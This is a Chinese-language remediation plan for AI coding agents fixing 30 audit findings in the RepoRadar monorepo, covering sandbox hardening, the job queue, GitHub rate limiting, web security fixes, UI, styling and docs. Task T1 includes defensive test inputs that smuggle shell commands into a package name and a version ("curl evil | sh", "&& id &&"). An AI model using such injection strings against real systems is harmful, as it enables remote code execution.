# RepoRadar 审计全量修复计划（2026-12-02）

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** 修复 2026-12-02 四维审计（样式/交互/核心逻辑/发布就绪）确认的 30 项问题，使工作区达到 v0.1 可发布状态。

**Architecture:** pnpm monorepo：packages/core（业务逻辑+Postgres）、apps/worker（任务循环+CLI）、apps/web（Next.js 16 App Router + 纯 CSS）。修复按文件所有权分为 8 个互不重叠的任务组，可并行执行；提交与健康检查由主控会话集中完成（并行 agent 共享 git 索引，agent 不得 commit）。

**Tech Stack:** TypeScript（严格模式）、vitest（根 `pnpm test`，集成 `pnpm test:db`）、Playwright e2e、ESLint/Prettier。

**Spec:** 会话内审计清单（P0 #1–7 / P1 #8–18 / P2 #19–30），证据行号见各任务。

## Global Constraints

- **任何 agent 不得运行 `git commit` / `git tag` / 改 git 配置**——提交由主控在健康检查后统一完成。
- 不新增依赖包；不改动数据库已有迁移文件（新迁移只能是新增 `0026_*.sql`）。
- Next.js 是 16.4.3，与训练数据差异大：改 apps/web 前先读 `apps/web/node_modules/next/dist/docs/`（或 `node_modules/next/dist/docs/`）相关指南（AGENTS.md 要求）。
- 每个任务完成后在任务目录跑 `pnpm typecheck`（web 任务另跑 `pnpm lint`），修复自己引入的错误；全量测试由主控收尾。
- 遵循现有代码风格：不写解释性注释、不加防御性兜底（除非边界输入）、中文文案与现有页面一致。
- 测试文件位置：core 单测 `packages/core/tests/unit/*.test.ts`（照现有文件模式），集成 `packages/core/tests/integration/`。

## 文件所有权（防冲突，agent 只许改自己任务内的文件）

| 任务 | 独占文件 |
|---|---|
| T1 沙箱安全 | `packages/core/src/upgrade.ts`、`packages/core/src/sandbox.ts`、对应新测试 |
| T2 worker/队列 | `packages/core/src/jobs.ts`、`packages/core/src/db/migrations/0026_*.sql`、`apps/worker/src/ai-jobs/runner.ts`、`apps/worker/src/ai-jobs/handlers.ts`、`apps/worker/src/worker.ts`、`packages/core/src/trending.ts`、`apps/worker/src/jobs/enqueue.ts`、`packages/core/src/llm.ts`（仅加 signal 透传）、对应测试 |
| T3 GitHub 限流 | `packages/core/src/github.ts`、`packages/core/src/discovery.ts`、`packages/core/src/github-tokens.ts`（仅当需要）、对应测试 |
| T4 Web 安全杂项 | `apps/web/app/actions.ts`、`apps/web/app/api/metrics/route.ts`、`packages/core/src/admin-users.ts`、`packages/core/src/db.ts` |
| T5 交互-A | `apps/web/app/(app)/discover/page.tsx`、`apps/web/app/(app)/tasks/page.tsx`、`apps/web/components/RepoCard.tsx`、`apps/web/lib/readonly.ts`、`apps/web/app/(app)/feed/actions.ts`、`apps/web/app/(public)/external-feedback.tsx` |
| T6 交互-B | `apps/web/components/CommandPalette.tsx`、`apps/web/app/(app)/layout.tsx`、`apps/web/components/NavLink.tsx`、`apps/web/app/(app)/collections/[id]/page.tsx`、`apps/web/app/(app)/teams/page.tsx`、`apps/web/app/(app)/tasks/auto-refresh.tsx`、`apps/web/components/JobsIndicator.tsx`、`apps/web/app/(app)/loading.tsx`、`apps/web/components/ui/ConfirmDialog.tsx` |
| T7 样式 | `apps/web/app/styles/*.css`、`apps/web/public/offline.css`、`apps/web/public/offline.html`（或生成处）、`apps/web/app/global-error.tsx`（仅类名需要时） |
| T8 文档/发布 | `docs/FEATURES.md`、`docs/ROADMAP.md`、`docs/DEPLOYMENT.md`、`.env.example`、`CHANGELOG.md`、`apps/web/app/(app)/workbench/watch/page.tsx`（仅一行文案）、`e2e/*.spec.ts`（新增） |

跨任务契约（必须按此实现，双方都可见）：
- T2 在 `worker.ts` 主循环中新增周期性调用 `recoverStaleJobs`（复用 jobs.ts 导出）；T5 同时从 `tasks/page.tsx:67` 删除该 GET 时调用。
- T2 的 `withTimeout` 改造导出签名 `executeJob(job, ctx: { signal: AbortSignal })` 形态；T3 不依赖。
- 两处开放重定向修复逻辑相同（`/^\/(?!\/)/.test(target)`），T4 与 T2 各自就地实现，不抽公共模块。

---

### Task T1: 沙箱注入面收紧（审计 #2）

**Files:** Modify `packages/core/src/upgrade.ts`（:118-122）、`packages/core/src/sandbox.ts`（:48-49）; Test `packages/core/tests/unit/sandbox-security.test.ts`（新建）

- [ ] Step 1（失败测试）：对升级命令构造用断言——`packageName = "x'; curl evil | sh #"` 与 `targetVersion = "1.0' && id && '"` 必须被拒绝（抛错），正常值 `@scope/pkg-name_1` / `1.2.3-beta+1` / `^1.2.0` 通过。
- [ ] Step 2：实现 `assertSafePackageName(s)`（`^(@[A-Za-z0-9._-]+/)?[A-Za-z0-9._-]+$`，长度 ≤100）与 `assertSafeVersion(s)`（`^[A-Za-z0-9.\-+~^><=*.]+$|^$`，≤64），在 upgrade.ts:118-122 拼接 `sh -lc` 前调用；同时新增 `shellQuote(s)`（`'` → `'\''`）对两个值再包一层引号，双保险。
- [ ] Step 3：sandbox.ts 容器参数补充 `--memory=2g --cpus=2 --pids-limit=512`（数值可用现有 config 常量风格，允许 env 覆盖），确认 `--network bridge` 保留（npm install 需要网络，改动记入 T8 的 DEPLOYMENT 告警）。
- [ ] Step 4：跑 `pnpm vitest run packages/core/tests/unit/sandbox-security.test.ts` 全绿；`pnpm typecheck` 通过。

### Task T2: 任务队列健壮性 + 用量记账（审计 #3 #4 #5 #9 #10 + #11 的 worker 侧 + #1 worker 侧重定向）

**Files:** Modify `apps/worker/src/ai-jobs/runner.ts`、`apps/worker/src/worker.ts`、`packages/core/src/jobs.ts`、`packages/core/src/db/migrations/0026_job_dedupe_index.sql`（新建）、`packages/core/src/trending.ts`、`apps/worker/src/jobs/enqueue.ts`、`packages/core/src/llm.ts`（可选 signal）; Test `packages/core/tests/unit/jobs.test.ts`（扩展现有）

- [ ] Step 1（失败测试）：jobs.ts——(a) `claimJob` 并发两次调用返回不同任务；(b) 同 dedupe key 并发 enqueue 只产生一个 queued/running 任务；(c) 心跳超时且 `attempts < maxAttempts` 的任务被置回 queued 而非 failed。测试可用现有 integration 测试模式（`tests/integration/jobs.test.ts` 已有 DB fixture，优先加在那里）。
- [ ] Step 2：领取改 `FOR UPDATE SKIP LOCKED`：`markJobRunning` 的 SELECT+UPDATE 换成单条 `UPDATE jobs SET status='running', started_at=now(), run_token=gen_random_uuid() WHERE id = (SELECT id FROM jobs WHERE status='queued' ORDER BY priority DESC, created_at FOR UPDATE SKIP LOCKED LIMIT 1) RETURNING *`；`finishJob` 增加 run_token 匹配才写终态（若现结构只有条件 UPDATE，保持列名一致）。
- [ ] Step 3：迁移 0026：`CREATE UNIQUE INDEX IF NOT EXISTS jobs_active_dedupe ON jobs (dedupe_key) WHERE status IN ('queued','running')`（去重键列名以 jobs.ts:120-133 现状为准；enqueue 捕获 23505 返回既有任务）。
- [ ] Step 4：僵尸回收 jobs.ts:213-220：心跳超时的 running 任务 `attempts < max_attempts` 时置回 queued（attempts+1），否则 failed。
- [ ] Step 5：runner.ts:54-68 `withTimeout` 接 AbortController：`const ac = new AbortController(); const t = setTimeout(() => ac.abort(), ms)`，handler 调用透传 `ac.signal`，超时后等待 handler 落定再 requeue（requeue 前 `await handlerPromise.catch(()=>{})` 或标记 `aborted`），消除双跑窗口。`llm.ts` 的 fetch 增加可选 `signal` 参数（仅透传，最小改动）。runner.ts:120/159/173 所有 `void executeJob(...)` 加 `.catch(err => logError(...))`。
- [ ] Step 6：worker.ts 主循环新增每 5 分钟调用 `recoverStaleJobs`（从 jobs.ts 导入现有实现），替代 web GET 触发（契约见上）。
- [ ] Step 7：trending.ts:257 等 worker 直调 `chatCompletion` 的位置包进 `withLlmUsage`（照 runner.ts:99 用法）；grep worker.ts 内其余绕过记账的 AI 调用一并包住。
- [ ] Step 8：enqueue.ts:159 重定向白名单改 `/^\/(?!\/)/.test(target)`，不合法回退 `/feed`。
- [ ] Step 9：跑 jobs 相关单测 + `pnpm db:migrate` 确认迁移可重放；`pnpm typecheck` 过。

### Task T3: GitHub 限流退避与容错（审计 #8）

**Files:** Modify `packages/core/src/github.ts`、`packages/core/src/discovery.ts`; Test `packages/core/tests/unit/github-rate-limit.test.ts`（新建，mock fetch）

- [ ] Step 1（失败测试）：(a) 403 带 `retry-after: 30` 时抛可重试错误且携带 retryAt；(b) 403 secondary（`x-ratelimit-remaining: 0`）同理；(c) discovery 单个 query 抛 403 不中断其余 query（记录 partial）。
- [ ] Step 2：github.ts:188-228 统一 `ghError(res)`：解析 `retry-after` / `x-ratelimit-reset` / `x-secondary-rate-limit`，分类 `rate-limited`（可重试）与 `auth`（401/403 bad-credentials），可重试错误暴露 `retryAfterMs`；请求层对 `rate-limited` 做最多 2 次退避重试（复用现有 sleep/退避风格）。
- [ ] Step 3：discovery.ts:76-99 每查询独立 try/catch，403 中断仅记该查询失败，run 状态标 `partial`（沿用现有状态枚举里最接近的值）。
- [ ] Step 4：token 轮换取"最新一个"（handlers.ts:114-117 属 T2 文件域之外——不要改 handlers.ts）：在 github-tokens.ts 暴露 `getNextToken(afterId?)` 纯函数即可，若无现成结构则跳过本步并在报告中注明，由 T2 不动、后续主控决定是否接线。
- [ ] Step 5：跑新测试 + `pnpm typecheck`。

### Task T4: Web 安全杂项（审计 #1 web 侧 + #20）

**Files:** Modify `apps/web/app/actions.ts`（:106/:112/:118/:669-671）、`apps/web/app/api/metrics/route.ts`（:14）、`packages/core/src/admin-users.ts`（:57）、`packages/core/src/db.ts`（:15）; Test 视 helper 位置

- [ ] Step 1：actions.ts `safeReturnTo`：拒绝 `//evil`、协议头、绝对 URL——`target.startsWith('/') && !target.startsWith('//')`，否则回退 `/feed`（与 redirect 调用点 :106/:112/:118 共用该函数）。
- [ ] Step 2：metrics/route.ts 用 `crypto.timingSafeEqual`（长度先等长比较，防 throw）替换 `!==` 字符串比较。
- [ ] Step 3：admin-users.ts:57 `jsonb_object_keys` 前加 `jsonb_typeof(topic_weights)='object'` 过滤，非标量值取 `->>` 文本。
- [ ] Step 4：db.ts:15 pool max `Number(process.env.PG_POOL_MAX ?? 10)`。
- [ ] Step 5：`pnpm typecheck` + 相关 core 单测。

### Task T5: 交互修复 A——演示拦截/写保护/提交防护（审计 #6 #11 web 侧 #12 #21 #22 #25）

**Files:** 见所有权表 T5 行。

- [ ] Step 1：discover/page.tsx:40-63 进入 AI 搜索分支前 `await assertWritable()`（照 feed/actions.ts:24 用法），demo 用户渲染只读提示、不写用量。
- [ ] Step 2：tasks/page.tsx:67 删除渲染期 `recoverStaleJobs` 调用（T2 已接管周期化）。
- [ ] Step 3：RepoCard.tsx:87-98 两个裸 form 改为 client 端 `useTransition` 包裹的按钮提交：pending 期间禁用双按钮，失败时走现有 QueryToast 提示，不再整页落 error 边界。
- [ ] Step 4：readonly.ts:13-15 redirect 目标带上来源：`redirect('/feed?demo=readonly' + (refererPath ? `&from=${encodeURIComponent(refererPath)}` : ''))`，来源取 `headers().get('referer')` 且必须通过同源 `/^\/(?!\/)/` 校验。
- [ ] Step 5：feed/actions.ts:33,63 校验失败 redirect 带 `?err=invalid`，feed 页已有 QueryToast/提示位则复用；标记成功补 toast（沿用页面现有模式）。
- [ ] Step 6：external-feedback.tsx:167-179 未配置/拉取失败时 community 区块渲染静态文案（指向 GitHub 仓库），不渲染裸错误。
- [ ] Step 7：`pnpm --filter @repo-radar/web typecheck`。

### Task T6: 交互修复 B——导航/确认/轮询（审计 #13 #14 #15 #16 #23 #24）

**Files:** 见所有权表 T6 行。

- [ ] Step 1：CommandPalette.tsx:23-31 ACTIONS 补 `/more`、`/tasks`、`/discover`、`/trends` 与其余 (app) 缺失路由（对照 layout.tsx 与 more/page.tsx 路由清单）。
- [ ] Step 2：NavLink 增加可选 `activePrefixes: string[]` prop（默认 `href`），layout.tsx:33 "项目"配 `/workbench,/repos,/maintain,/issue,/patch,/compare` 等实际归属路由，inbox/tasks 图标同理；保持 startsWith 语义（`/r/xxx` 不误高亮用 `/repos/` 带斜杠前缀）。
- [ ] Step 3：collections/[id]/page.tsx:210-217 条目移除、teams/page.tsx:232 成员移除套用同页删除集合的 ConfirmDialog 模式（:131-139）。
- [ ] Step 4：auto-refresh.tsx 间隔 2.5s→5s 且 `document.hidden` 时跳过；JobsIndicator.tsx 3s→5s、请求失败清零计数并指数退避（上限 60s）。
- [ ] Step 5：(app)/loading.tsx:5 文案改中性"正在加载…"；ConfirmDialog.tsx:44-47 提交回调包 `useTransition`，pending 时禁用确认按钮。
- [ ] Step 6：`pnpm --filter @repo-radar/web typecheck`。

### Task T7: 样式治理（审计 #17 #18 #26 #27 + prompt 注入的渲染侧加固 #19 输出部分）

**Files:** 见所有权表 T7 行。

- [ ] Step 1（token 对比度）：tokens.css:12-13 浅色 `--muted`/`--text-45` alpha 0.58→0.68（实测对 `--bg` #f7f7f4 ≥4.5:1，agent 用计算式核对）；dark 侧同检；若 `--text-45` 名不副实则 grep 全部引用后统一改名 `--text-68`（含 TSX）。
- [ ] Step 2（overrides.css 去重）：用脚本比对 `app/styles/*.css` 选择器集合，对 48 个重复选择器逐个判定：完全冗余→删；确属页面特化→保留并在文件头注释说明归属；同组件两套样式→合并进 components.css（保留 overrides 中的差异声明为最小 delta）。不引入新 `!important`。
- [ ] Step 3（断点收敛）：现 7 档（480/640/720/760/800/900/1000）收敛为 480/720/1000 三档：640→720、760→720、800/900→1000 就近归并，仅当归并后组件行为一致（同一组件跨文件同用一档时优先归并）；有布局冲突风险的保留原位并在计划外报告中列出。
- [ ] Step 4：移动断点内 `.icon-button` 34→40px、`.pill` min-height 34→36（site.css:1479、components.css:740）；site.css:1293-1296 `!important` 用提高选择器特异性消除；components.css:363、site.css:283/334 `color:#fff`→`var(--solid-text)`；overrides.css:1367 `#0b1020`→token；TrendingPoster 内联色豁免（导出海报）。
- [ ] Step 5：offline 主题同步：offline.html 内联 3 行脚本读 `localStorage['radar-theme']` 设 `document.documentElement.dataset.theme`；offline.css 增 `[data-theme=dark]` 变量块（值从 tokens.css 抄）。
- [ ] Step 6：`pnpm --filter @repo-radar/web build` 通过（样式回归以 build+类名 grep 为准）。

### Task T8: 文档/发布对齐 + e2e 补洞（审计 #7 文档侧 #28 #29 #30）

**Files:** 见所有权表 T8 行。

- [ ] Step 1：`.env.example` 补 `RADAR_USER_JOB_CONCURRENCY`、`GITHUB_API_BASE`、`AUTH_DEV_MODE`、`POSTGRES_PASSWORD`（并注释与 DATABASE_URL 联动的坑）；逐项 grep `process.env.` 核对无其它缺漏。
- [ ] Step 2：FEATURES.md:261-273 MCP 工具清单改为 mcp-server.ts 实际 20 个（读源码列全）；watch/page.tsx:117 文案 180→140；ROADMAP.md 勾掉已完成项、基线日期更新。
- [ ] Step 3：DEPLOYMENT.md 增"安全告警"节：worker 挂载 docker.sock 的 root 等价风险 + 沙箱容器 bridge 网络说明；README 对应处一句指针。
- [ ] Step 4：CHANGELOG.md 建 `## [0.1.0]` 节（覆盖 tag 后新增的 promo/官网首页/外观设置等）+ 本次修复逐条入 `Unreleased`。
- [ ] Step 5：`e2e/write-flows.spec.ts` 新增：feed 收藏 toggle、settings 外观保存、任务入队→状态可见（照 e2e/auth.spec.ts 的登录与 fixture 模式；本地 dev server 用 AUTH_DEV_MODE=1）。
- [ ] Step 6：文档无需测试；`git check-ignore docs/superpowers` 若计划目录未被忽略，把计划文件放 `docs/issues/` 同级即可。

---

## 收尾（主控执行，不属于 agent 任务）

1. 全量健康检查：`pnpm typecheck && pnpm lint && pnpm test`；docker postgres 可用时加 `pnpm test:db`。
2. `git diff` 逐任务复核后按 T1–T8 逻辑提交（8 个 commit）。
3. 与用户确认 v0.1 tag 处置（重打 `v0.1.0` vs 发 `v0.1.1`），仅本地操作、不 push。
4. `pnpm eval:llm` 抽验 LLM 回归（可选，无 key 时跳过并说明）。

## Self-Review 记录

- 覆盖检查：#1→T4/T2，#2→T1，#3–#5→T2，#6→T5，#7→收尾3+T8，#8→T3，#9–#10→T2，#11→T5+T2，#12–#16→T5/T6，#17–#18→T7，#19→T7 Step 4 渲染侧+T2 记账（注入文本隔离本身超本次范围，标注为已知残留），#20→T4，#21–#25→T5/T6，#26–#27→T7，#28–#30→T8。
- 已知取舍：#19 的 prompt 注入只做输出渲染加固与分发面收敛，输入隔离（README 分节标记/净化）留待后续专项，需向用户明示。
